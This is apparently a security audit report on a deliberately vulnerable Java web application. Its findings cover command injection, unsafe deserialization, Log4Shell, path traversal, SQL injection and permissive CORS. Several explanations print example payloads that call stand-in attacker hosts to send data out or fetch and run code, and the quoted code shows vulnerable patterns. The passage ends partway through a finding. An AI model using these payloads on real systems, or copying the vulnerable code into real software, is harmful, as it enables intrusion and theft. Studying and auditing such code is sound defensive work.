
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Unauthenticated RMI registry and exported remote object on port 1099
- **File**: `src/main/java/org/joychou/RMI/Server.java:19`
- **CWE**: CWE-306
- **Evidence**:
```java
            Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
            LocateRegistry.createRegistry(1099);
            Registry registry = LocateRegistry.getRegistry();
            registry.bind("Hello", stub);
```
- **Explanation**: `LocateRegistry.createRegistry(1099)` creates a registry with no `RMISecurityManager`/policy and no access control, and `UnicastRemoteObject.exportObject(obj, 0)` exports the object on an anonymous listening port reachable from any host that can reach the JVM. Any network peer can call `LocateRegistry.getRegistry(host, 1099).list()` to enumerate bound services and then obtain the stub to invoke remote methods, with no authentication or authorization step anywhere in the flow. Exposing an RMI endpoint this way is the classic Java deserialization attack surface: the RMI transport (including the DGC/unreferenced-object endpoint) deserializes objects sent by the peer, and no `sun.rmi.server.serialFilter` / `ObjectInputFilter` is configured, so well-known gadget chains (CommonsCollections, etc. present on the classpath) can lead to remote code execution. At a minimum this yields unauthenticated service discovery and remote method invocation of an internal service that should never be publicly reachable.

### [MEDIUM] RMI traffic transmitted without confidentiality or integrity protection
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-319
- **Evidence**:
```java
            LocateRegistry.createRegistry(1099);
            Registry registry = LocateRegistry.getRegistry();
            registry.bind("Hello", stub);
```
- **Explanation**: The registry is created with plain `createRegistry(int port)` and the stub is exported with `UnicastRemoteObject.exportObject(obj, 0)`, so all RMI traffic (registry lookups, serialized objects and call arguments/return values) travels over cleartext TCP. An attacker in a network position (ARP spoofing, malicious switch/port mirror, compromised hop) can sniff the registry bindings to map internal services and, more critically, inject or tamper with the serialized RMI traffic, since no `RMIClientSocketFactory`/`RMIServerSocketFactory` backed by SSL/TLS (`sun.rmi.transport.proxy.*`, `SSLServerSocketFactory` / `SSLSocketFactory`) is used. This also makes man-in-the-middle deserialization attacks feasible against the client and server.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter (`/codeinject`)
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
    @GetMapping("/codeinject")
    public String codeInject(String filepath) throws IOException {

        String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
        return WebUtils.convertStreamToString(process.getInputStream());
    }
```
- **Explanation**: The user‑controlled `filepath` request parameter is concatenated directly into a string that is handed to `sh -c`. Because the whole string is parsed by the shell (not passed as discrete argv to `ProcessBuilder`), any shell metacharacter lets the attacker terminate `ls` and run arbitrary commands as the JVM user. E.g. `GET /codeinject?filepath=/tmp;cat /etc/passwd`, or `?filepath=/tmp;curl http://attacker/$(cat /etc/shadow)` for full RCE, data theft and lateral movement. There is no allow‑list validation, no quoting/escaping, and no authentication on the endpoint.

### [CRITICAL] OS Command Injection via `Host` header (`/codeinject/host`)
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
        String host = request.getHeader("host");
        logger.info(host);
        String[] cmdList = new String[]{"sh", "-c", "curl " + host};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The `Host` header — fully attacker‑controlled (both directly and via HTTP request smuggling / cache‑poisoning / SSRF‑style proxying) — is concatenated into a `sh -c` command line. Sending `Host: example.com;cat /etc/passwd` or `Host: x; wget http://evil/$(id)` results in arbitrary command execution on the server, with the command output returned verbatim in the HTTP response, making exploitation trivial (one request = full RCE + output exfiltration).

### [HIGH] Command injection survives incomplete blacklist filter in `/codeinject/sec`
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78 (CWE-693 / protection mechanism failure)
- **Evidence**:
```
        String filterFilePath = SecurityUtil.cmdFilter(filepath);
        if (null == filterFilePath) {
            return "Bad boy. I got u.";
        }
        String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: The "secure" endpoint only blacklists characters/keywords and then still interpolates the value into a `sh -c` command line with no quoting. Black‑list sanitisation of shell input is bypassable (e.g. `%0a` newline as a command separator, `$'\n'`, brace/parameter expansion such as `{cat,/etc/passwd}`, IFS tricks, or any metacharacter not on the list), so an attacker can still achieve arbitrary command execution. The only correct fix is to avoid the shell entirely: `new ProcessBuilder("ls", "-la", filepath)` with an allow‑list (path canonicalisation) check.

### [LOW] Log injection / CRLF forging via unsanitized `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:43`
- **CWE**: CWE-117
- **Evidence**:
```
        String host = request.getHeader("host");
        logger.info(host);
```
- **Explanation**: The `Host` header value is written to the log without stripping CR/LF or newlines. An attacker can inject fabricated log entries (`Host: a%0a2024-01-01 INFO ... admin login success`), which corrupts audit trails and, when the logs are later rendered in a web log viewer or piped into other tooling, can lead to log‑spoofing or secondary injection.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS Origin header reflected into Access-Control-Allow-Origin with credentials allowed
- **File**: `src/main/java/org/joychou/controller/Cors.java:26`
- **CWE**: CWE-942 (Untrusted Cross-Domain Embedding / Permissive CORS policy with credentials) — also CWE-346 (Origin Validation Error)
- **Evidence**:
```
   25      @GetMapping("/vuln/origin")
   26      public String vuls1(HttpServletRequest request, HttpServletResponse response) {
   27          String origin = request.getHeader("origin");
   28          response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
   29          response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
   30          return info;
   31      }
```
- **Explanation**: The `/cors/vuln/origin` endpoint takes the attacker-controlled `Origin` request header verbatim and echoes it back in the `Access-Control-Allow-Origin` response header, while simultaneously setting `Access-Control-Allow-Credentials: true`. The browser therefore trusts *any* origin and is allowed to send and read authenticated (cookie/session) responses from that origin. An attacker hosts a page on `evil.com` containing:

```html
<script>
fetch('https://target/cors/vuln/origin', {credentials: 'include'})
  .then(r => r.text())
  .then(d => new Image().src = 'https://attacker.tld/?' + encodeURIComponent(d));
</script>
```

The victim's browser attaches their session cookies, the server responds with `Access-Control-Allow-Origin: https://evil.com` + `Access-Control-Allow-Credentials: true`, and the attacker's script reads the full cross-origin response body — completely bypassing the Same-Origin Policy. The impact is arbitrary read of authenticated data (session-scoped information, CSRF-token endpoints, user PII) on behalf of any logged-in user. Because the response is fully attacker-readable, this also enables CSRF token theft for other flows on the same site. The fix is to validate `Origin` against a strict server-side allowlist (never reflect it) and to omit `Access-Control-Allow-Credentials` unless the validated origin genuinely requires credentialed access; `Vary: Origin` must also be set to prevent cache poisoning.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Deserialization of Attacker-Controlled Cookie (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```java
        String rememberMe = cookie.getValue();
        byte[] decoded = Base64.getDecoder().decode(rememberMe);

        ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
        ObjectInputStream in = new ObjectInputStream(bytes);
        in.readObject();
        in.close();
```
- **Explanation**: The raw value of the `rememberMe` cookie is Base64-decoded and passed directly to a plain `ObjectInputStream.readObject()` with no class allow-list, no integrity/signature check and no authentication required (the mapping is on a public `@RestController` path). Any unauthenticated remote attacker can craft a serialized gadget chain (e.g. `ysoserial CommonsCollections5/1/7`, CommonsBeanutils, Spring, etc.), Base64-encode it, send it as the cookie, and obtain arbitrary code execution on the JVM host. This is the classic Java deserialization RCE pattern.

### [CRITICAL] Jackson Polymorphic Deserialization with Default Typing Enabled (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```java
        ObjectMapper mapper = new ObjectMapper();
        mapper.enableDefaultTyping();
        try {
            Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` makes Jackson honor the `@class`/array type-id embedded in the JSON, and the request parameter `payload` is fully attacker controlled (`/deserialize/jackson?payload=...`). An attacker supplies a malicious polymorphic type such as `com.sun.rowset.JdbcRowSetImpl` with `dataSourceName=ldap://attacker/...` (or `org.springframework.context.support.ClassPathXmlApplicationContext`), triggering JNDI lookup / arbitrary object instantiation and remote code execution. The commented-out payload on line 87 documents exactly this exploit (`JndiRealmFactory` + `ldap://...`).

### [HIGH] Deserialization Protected Only by a Class Blacklist (Bypassable)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-502
- **Evidence**:
```java
            AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
            in.readObject();
```
- **Explanation**: The "secure" endpoint still deserializes untrusted, unsigned cookie bytes and relies solely on a deny-list inside `AntObjectInputStream`. Deny-lists are inherently bypassable: any gadget class not enumerated (CommonsBeanutils, Spring's `MethodInvokingFactoryBean`, Groovy `MethodClosure`, JDK-only chains such as `SunMSCAPI`/`TemplatesImpl` variants, or newly disclosed classes) passes the check and yields RCE. The only safe pattern is an allow-list of expected classes (or signed, non-serialized tokens) applied before `readObject()`.

### [LOW] Internal Exception Details Reflected to the Client
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:81`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (InvalidClassException e) {
            logger.info(e.toString());
            return e.toString();
        }
```
- **Explanation**: The exception message is returned verbatim in the HTTP response. Because the message contains the blocked class name and deserialization internals, it turns the filter into an oracle: an attacker can enumerate which gadget classes are and are not blacklisted (and confirm the library versions on the classpath) while brute-forcing a working chain toward RCE.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Remote Code Execution via Fastjson polymorphic deserialization (autoType)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502 (Improper Restriction of Excessive Serialization / Deserialization of Untrusted Data)
- **Evidence**:
```java
    @RequestMapping(value = "/deserialize", method = {RequestMethod.POST})
    @ResponseBody
    public String Deserialize(@RequestBody String params) {
        // 如果Content-Type不设置application/json格式，post数据会被url编码
        try {
            // 将post提交的string转换为json
            JSONObject ob = JSON.parseObject(params);
            return ob.get("name").toString();
```
- **Explanation**: The controller takes the raw HTTP request body and passes it straight into `com.alibaba.fastjson.JSON.parseObject()`. Fastjson honors the `@type` key for polymorphic type resolution, so an attacker can choose which arbitrary class on the classpath is instantiated and populated. The `main()` method in this very file ships a working `TemplatesImpl` gadget byte-code payload (`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` + `_bytecodes`), which is the standard fastjson RCE chain — posting it (with autoType enabled/whitelisted-bypassable, or with a vulnerable fastjson ≤1.2.24/≤1.2.47 where `autoTypeSupport`/`ParserConfig` checks are bypassable) causes arbitrary static initializer / `newTemplates()` execution of the embedded class, i.e. arbitrary command execution on the server as the JVM user (the sample payload runs `open -a Calculator`; an attacker would run `curl|sh`, reverse shell, etc.). Because the endpoint is unauthenticated (`@RequestMapping` with no security annotations) and reachable by any POST with a JSON body, this is unauthenticated RCE. Fix: never deserialize untrusted input with fastjson autoType; upgrade to fastjson2 / Jackson with a strict `ObjectMapper` and `activateDefaultTyping` disabled, and add fastjson `safeMode` (`ParserConfig.getGlobalInstance().setSafeMode(true)`) plus an autoType deny-list.

### [LOW] Verbose exception details reflected to the client
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:26`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
        } catch (Exception e) {
            return e.toString();
        }
```
- **Explanation**: Any parsing/type-resolution failure is returned verbatim in the HTTP response. Fastjson errors such as `autoType is not support. <className>`, `expect ':' at ...`, or gadget-class loading failures disclose the exact library version, the state of `autoTypeSupport`, and whether specific classes/gadgets exist on the classpath. This lets an attacker fingerprint the fastjson build and iteratively test autoType bypass gadgets against the live endpoint before launching the RCE above. Return a generic error message and log the exception server-side.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Path traversal in uploaded filename allows arbitrary file write
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```
        try {
            // Get the file and save it somewhere
            byte[] bytes = file.getBytes();
            Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
            Files.write(path, bytes);

            redirectAttributes.addFlashAttribute("message",
                    "You successfully uploaded '" + UPLOADED_FOLDER + file.getOriginalFilename() + "'");
```
- **Explanation**: `MultipartFile.getOriginalFilename()` returns the raw, client-supplied `filename` from the `Content-Disposition` header; Spring/Tomcat do not strip directory components. The value is concatenated onto `/tmp/` and passed straight to `Paths.get()`, so a request such as `multipart/form-data` with `filename="../../../../root/.ssh/authorized_keys"` (or `../../../etc/cron.d/x`, `../../../opt/app/application.properties`, `../../../opt/app/spring-boot-app.jar`) resolves outside the intended folder. `Files.write()` creates/overwrites the target with fully attacker-controlled bytes. Because the JVM frequently runs as root (typical container deployment), this is arbitrary file write → code execution (cron jobs, SSH keys, replacing jars/config, planting a JSP/web shell in a statically served directory) and also allows destroying arbitrary files (DoS).

### [HIGH] Unrestricted file upload with no type, extension or content validation
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:50`
- **CWE**: CWE-434
- **Evidence**:
```
    @PostMapping("/upload")
    public String singleFileUpload(@RequestParam("file") MultipartFile file,
                                   RedirectAttributes redirectAttributes) {
        if (file.isEmpty()) {
            // 赋值给uploadStatus.html里的动态参数message
            redirectAttributes.addFlashAttribute("message", "Please select a file to upload");
            return "redirect:/file/status";
        }
```
- **Explanation**: The `/file/upload` handler performs no validation at all (no extension whitelist, no MIME check, no magic-byte/image check, no size cap) and stores the file verbatim under the attacker-chosen original name in the world-writable, world-readable `/tmp/` directory with a fully predictable path. An attacker can upload HTML/JS/SVG, scripts, binaries, or oversized files, and then reference them by a known path (e.g. via an LFI, a static handler, or by chaining with the traversal above). Predictable, un-sandboxed filenames in a shared `/tmp` also enable local symlink/prediction attacks by other local users.

### [MEDIUM] Path traversal in the "picture only" upload endpoint
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```
            byte[] bytes = multifile.getBytes();
            Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
            Files.write(path, bytes);
```
- **Explanation**: The suffix whitelist, MIME blacklist and `ImageIO` check constrain the *content/extension*, but the destination path is still built from the unsanitized original filename (`/tmp/` + `filename`). A filename such as `../../../../var/www/html/static/logo.jpg` or `../../../../home/app/uploads/index.jpg` passes all three checks and writes the file outside `/tmp`, letting an attacker overwrite existing files (defacement of static assets, replacing user-uploaded content, corrupting application data). An image polyglot (valid GIF/PNG with embedded script/HTML payload) makes the written file XSS-hostile if it is later served or inlined.

### [MEDIUM] Arbitrary content written to disk before validation and left behind (orphaned temp file)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:174`
- **CWE**: CWE-434
- **Evidence**:
```
    private File convert(MultipartFile multiFile) throws Exception {
        String fileName = multiFile.getOriginalFilename();
        String suffix = fileName.substring(fileName.lastIndexOf("."));
        UUID uuid = Generators.timeBasedGenerator().generate();
        randomFilePath = UPLOADED_FOLDER + uuid + suffix;
        // 随机生成一个同后缀名的文件
        File convFile = new File(randomFilePath);
        boolean ret = convFile.createNewFile();
        if (!ret) {
            return null;
        }
        FileOutputStream fos = new FileOutputStream(convFile);
        fos.write(multiFile.getBytes());
        fos.close();
        return convFile;
    }
```
- **Explanation**: `convert()` is invoked at line 93 **before** any of the three checks, and it persists the complete, still-unvalidated upload to `/tmp/<time-based-uuid><suffix>` where `suffix` is taken directly from the attacker-supplied filename (so any extension, e.g. `.jsp`, `.html`, `.sh`, `.php`, is accepted). The rejection branches do not clean this temp file: the suffix-rejection branch (lines 105–109) deletes `filePath`, i.e. the *final* path that has not been created yet, and the MIME-rejection branch (lines 121–127) also deletes only `filePath`; `deleteFile(randomFilePath)` is only reached at line 132. An attacker can therefore stage arbitrary content with an arbitrary extension at a known (though UUID-named) path inside a world-writable `/tmp`, and can trivially exhaust disk space by repeating this (no size limit anywhere). Such leftover files become directly dangerous when combined with any local-file-inclusion / template-inclusion / static-serving path in the application, or with shared-host symlink attacks on `/tmp`.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] JWT session cookie set without the HttpOnly attribute
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-1004
- **Evidence**:
```
        String token = JwtUtils.generateTokenByJavaJwt(loginUser);
        Cookie cookie = new Cookie(COOKIE_NAME, token);

        cookie.setMaxAge(86400);    // 1 DAY
        cookie.setPath("/");
        cookie.setSecure(true);
        response.addCookie(cookie);
```
- **Explanation**: The application issues the authentication token as the `USER_COOKIE` cookie but never calls `cookie.setHttpOnly(true)` (and does not set `SameSite` via the `Cookie`/header attributes). Because the cookie is readable from JavaScript, any XSS on the site (including reflected/stored HTML rendered elsewhere in this same app, e.g. the `/jwt/getName` response body that echoes cookie-derived content) allows an attacker to run `document.cookie` and exfiltrate the bearer JWT to an external origin. Since `/jwt/getName` and other protected endpoints authenticate purely on this cookie, the stolen token yields full account takeover for the cookie's 24-hour lifetime, bypassing the server-side session entirely. HttpOnly cookies are invisible to `document.cookie`, so enabling it removes this token-theft path.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4j JNDI Lookup Injection (Log4Shell) via unsanitized request parameter
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 (Expression Language Injection) / CWE-502 (Improper Validation of Serialized Object leading to JNDI lookup RCE)
- **Evidence**:
```
    /**
     * http://localhost:8080/log4j?token=${jndi:ldap://127.0.0.1:1389/0iun75}
     * Default: error/fatal/off
     * Fix: Update log4j to lastet version.
     */
    @RequestMapping(value = "/log4j")
    public String log4j(String token) {
        logger.error(token);
        return token;
    }
```
- **Explanation**: The `/log4j` endpoint takes the raw `token` request parameter with no validation or sanitization and passes it directly into the Log4j message. Log4j2's message substitution/lookup support resolves `${...}` expressions in logged messages, so an unauthenticated attacker can send `GET /log4j?token=${jndi:ldap://attacker.com/exp}` (or the `${${lower:j}ndi:...}` / `${::-j}` variants to bypass naive filters). This triggers an outbound LDAP/RMI/DNS lookup controlled by the attacker; combined with a malicious LDAP reference or local gadget classes this yields remote code execution on the JVM, plus SSRF into internal networks and credential leakage through the outbound request. The endpoint has no authentication and `@RequestMapping` accepts any HTTP method, so it is trivially reachable. Remediation: upgrade to log4j-core ≥ 2.17.x (and remove JndiLookup via `log4j2.formatMsgNoLookups=true` / patch the jar), and never log unsanitized user input.

### [LOW] Reflected user input in response and log forging
- **File**: `src/main/java/org/joychou/controller/Log4j.java:21`
- **CWE**: CWE-117 (Improper Output Neutralization for Logs) / CWE-79 (potential reflected injection)
- **Evidence**:
```
    public String log4j(String token) {
        logger.error(token);
        return token;
    }
```
- **Explanation**: The same unvalidated `token` value is both written to the log and echoed straight back in the HTTP response. Because Log4j's pattern layout does not neutralize CRLF, an attacker can inject `\r\n` (URL-encoded `%0d%0a`) to forge fake log entries or split/redirect log lines used by SIEM tooling, poisoning audit trails. Echoing the input unescaped is also a latent reflected-injection sink: if the response is ever served through a renderer/content type that is HTML (e.g. behind a proxy or a converter change), it becomes directly exploitable reflected XSS. Sanitize/whitelist the input before logging and avoid reflecting it verbatim.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Unauthenticated Arbitrary File Read via Path Traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
    @GetMapping("/path_traversal/vul")
    public String getImage(String filepath) throws IOException {
        return getImgBase64(filepath);
    }
...
        File f = new File(imgFile);
        if (f.exists() && !f.isDirectory()) {
            byte[] data = Files.readAllBytes(Paths.get(imgFile));
            return new String(Base64.encodeBase64(data));
```
- **Explanation**: The `filepath` request parameter is passed straight from the HTTP request into `new File(...)` / `Files.readAllBytes(Paths.get(...))` with no canonicalization, no restriction to a base directory, and no validation of `..` sequences, null bytes or absolute paths. An attacker simply supplies a traversal or absolute path — e.g. `GET /path_traversal/vul?filepath=../../../../etc/passwd`, `?filepath=/etc/shadow`, or on Windows `?filepath=C:\Windows\win.ini` — and the server reads the file and returns its contents Base64-encoded in the HTTP response, giving unauthenticated disclosure of any file readable by the JVM user (credentials, config with DB keys, source code, SSH keys, `/proc/self/environ`). This is a classic arbitrary-file-read / path traversal flaw; note the class also documents the attack URL in its comment, confirming the behavior is reachable.

### [MEDIUM] Sensitive Data Written to Application Logs from User Input
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:41`
- **CWE**: CWE-117
- **Evidence**:
```java
        logger.info("Working directory: " + System.getProperty("user.dir"));
        logger.info("File path: " + imgFile);
```
- **Explanation**: The attacker-controlled path (and the server's internal working directory) is concatenated into the log message without any sanitization of CR/LF characters. An attacker can inject `\r\n` sequences in the `filepath` parameter to forge log entries, poison log-aggregation/SIEM data, or hide their traversal activity; the working-directory leak also aids crafting exact traversal depths.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress Expression Injection

- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-95 / CWE-94 (Expression Language Injection → Code Injection)
- **Evidence**:
```
    @RequestMapping("/vuln1")
    public String vuln1(HttpServletRequest req) throws Exception{
        String express = WebUtils.getRequestBody(req);
        System.out.println(express);
        ExpressRunner runner = new ExpressRunner();
        DefaultContext<String, Object> context = new DefaultContext<String, Object>();
        Object r = runner.execute(express, context, null, true, false);
        System.out.println(r);
        return r.toString();
    }
```
- **Explanation**: The raw HTTP request body is taken verbatim (`WebUtils.getRequestBody`) and handed straight to `ExpressRunner.execute()` as an QLExpress script, with no whitelist/allowlist, no sandboxing, and no restriction of dangerous methods or classes. QLExpress scripts can instantiate arbitrary Java objects and invoke any method reachable from the classpath, so an unauthenticated attacker (the mapping has no auth check) gets full remote code execution in the context of the application JVM.

  Concrete exploitation: a POST to `/qlexpress/vuln1` with a body such as
  ```
  url = 'http://attacker.tld/evil.jar';
  classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
  classLoader.loadClass('Hello').newInstance();
  ```
  (exactly as shown in the method's own Javadoc comment) loads and instantiates attacker-supplied bytecode. Simpler payloads such as `new java.lang.ProcessBuilder(["/bin/bash","-c","id"]).start()` or `Runtime.getRuntime().exec(...)` achieve the same without an external server. The result is echoed back via `r.toString()`, giving the attacker command output (blind RCE if suppressed).

  Impact: complete compromise of the application server, source/config/credential theft, lateral movement, and persistence. Contrast with the `/sec` handler, which enables `QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true)` and restricts methods; `/vuln1` applies none of those controls.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via `Runtime.exec` in `/rce/runtime/exec`
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        StringBuilder sb = new StringBuilder();

        try {
            Process p = run.exec(cmd);
            BufferedInputStream in = new BufferedInputStream(p.getInputStream());
            BufferedReader inBr = new BufferedReader(new InputStreamReader(in));
            String tmpStr;

            while ((tmpStr = inBr.readLine()) != null) {
                sb.append(tmpStr);
            }
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.getRuntime().exec()` on an unauthenticated `@GetMapping`, and the process output is echoed back in the HTTP response. Any remote user can execute arbitrary system commands with the privileges of the application user, e.g. `GET /rce/runtime/exec?cmd=cat%20/etc/passwd` or `?cmd=/bin/sh -c curl http://attacker/x|sh`, giving full host compromise and data exfiltration (the command output is returned directly, making blind exploitation unnecessary).

### [CRITICAL] OS Command Injection via `ProcessBuilder` with `/bin/sh -c`
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {

        StringBuilder sb = new StringBuilder();

        try {
            String[] arrCmd = {"/bin/sh", "-c", cmd};
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
```
- **Explanation**: User input from the `cmd` query parameter is handed to a shell (`/bin/sh -c`), so shell metacharacters are fully interpreted (`;`, `|`, backticks, `$()`). A request such as `GET /rce/ProcessBuilder?cmd=whoami;cat /etc/shadow` executes attacker-controlled commands as the application user, and the output is returned in the response body — a direct, unauthenticated remote code execution primitive.

### [CRITICAL] Remote Code Execution via Nashorn Script Engine Loading Attacker-Controlled URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("/jscmd")
    public void jsEngine(String jsurl) throws Exception{
        // js nashorn javascript ecmascript
        ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        String cmd = String.format("load(\"%s\")", jsurl);
        engine.eval(cmd, bindings);
    }
```
- **Explanation**: The user-supplied `jsurl` is interpolated into a JavaScript `load("...")` call and evaluated by the Nashorn engine. Because Nashorn has full Java interop, the loaded script can call `java.lang.Runtime.getRuntime().exec(...)` and obtain RCE. In addition, the value is attacker-controlled and unsandboxed, so an attacker can point it at any internal/external host (`file:///etc/passwd`, `http://169.254.169.254/...`) which is both remote code execution and an SSRF vector; the `\"` quoting can even be broken out of by supplying `jsurl=x");<js>;//`.

### [CRITICAL] Unsafe Deserialization via SnakeYAML `Yaml.load()`
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```java
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        Yaml y = new Yaml();
        y.load(content);
    }
```
- **Explanation**: `new Yaml()` uses the default `Constructor`, which honors arbitrary global tags (`!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/poc.jar"]]]]`). An unauthenticated request to `/rce/vuln/yarm?content=...` therefore instantiates attacker-chosen classes and loads a remote JAR, producing remote code execution (the classic SnakeYAML/CVE-2022-1471 style gadget). The same input reaches the endpoint from any network client.

### [CRITICAL] Remote Code Execution via `GroovyShell.evaluate()` of User Input
- **File**: `src/main/java/org/joychou/controller/Rce.java:128`
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("groovy")
    public void groovyshell(String content) {
        GroovyShell groovyShell = new GroovyShell();
        groovyShell.evaluate(content);
    }
```
- **Explanation**: The raw `content` parameter is compiled and executed as Groovy code with a default `GroovyShell` (no `SecureASTCustomizer`/sandbox). Groovy code can invoke arbitrary Java APIs, e.g. `?content="touch /tmp/pwn".execute()` or `"id".execute().text`, giving unauthenticated remote command execution on the server.

### [LOW] Internal Exception Details Returned to the Client
- **File**: `src/main/java/org/joychou/controller/Rce.java:53`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (Exception e) {
            return e.toString();
        }
```
- **Explanation**: The handlers return `e.toString()` (and the same pattern appears at line 79, plus `throws Exception` in `jsEngine`/`groovyshell`/`yarm`) directly in the HTTP response. This leaks internal class names, file paths, and library versions used by the failed command/script/YAML operation, which helps an attacker tailor payloads (e.g., confirming whether a shell exists, the JDK/Nashorn version, or the SnakeYAML version in use).

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC query
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
            // sqli vuln code
            Statement statement = con.createStatement();
            String sql = "select * from users where username = '" + username + "'";
            logger.info(sql);
            ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL string and executed with a plain `Statement`. An attacker can break out of the quoted literal (`username=joychou' or '1'='1`) to dump the whole `users` table — the handler then returns `username` and `password` for every row in the HTTP response. With stacked/UNION-capable drivers or `allowMultiQueries=true` in the JDBC URL, this escalates to arbitrary data exfiltration and modification of the database.

### [CRITICAL] SQL Injection — PreparedStatement built from concatenated string
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
            String sql = "select * from users where username = '" + username + "'";
            PreparedStatement st = con.prepareStatement(sql);

            logger.info(st.toString());
            ResultSet rs = st.executeQuery();
```
- **Explanation**: A `PreparedStatement` is created, but the SQL text is assembled by string concatenation *before* preparation and no `?` placeholder is bound. Parameterization therefore has no effect: `username=joychou' or '1'='1` (or a UNION payload) alters the executed query and returns all users' usernames and passwords, which are echoed back in the response body.

### [CRITICAL] SQL Injection in MyBatis endpoints (unsanitized parameter passed to mapper)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
    @GetMapping("/mybatis/vuln01")
    public List<User> mybatisVuln01(@RequestParam("username") String username) {
        return userMapper.findByUserNameVuln01(username);
    }
```
- **Explanation**: The raw `username` parameter is forwarded to the vulnerable mapper method (the "vuln01/vuln02" mappers interpolate the value with `${}` into the query, per the documented payload `joychou' or '1'='1` -> `select * from users where username = 'joychou' or '1'='1'`). Any attacker-supplied SQL fragment is executed, allowing full read (and, depending on DB account privileges, write) access to the database; the resulting `User` objects, including password fields, are serialized into the JSON response.

### [HIGH] SQL Injection in MyBatis endpoints (second sink)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```java
    @GetMapping("/mybatis/vuln02")
    public List<User> mybatisVuln02(@RequestParam("username") String username) {
        return userMapper.findByUserNameVuln02(username);
    }
```
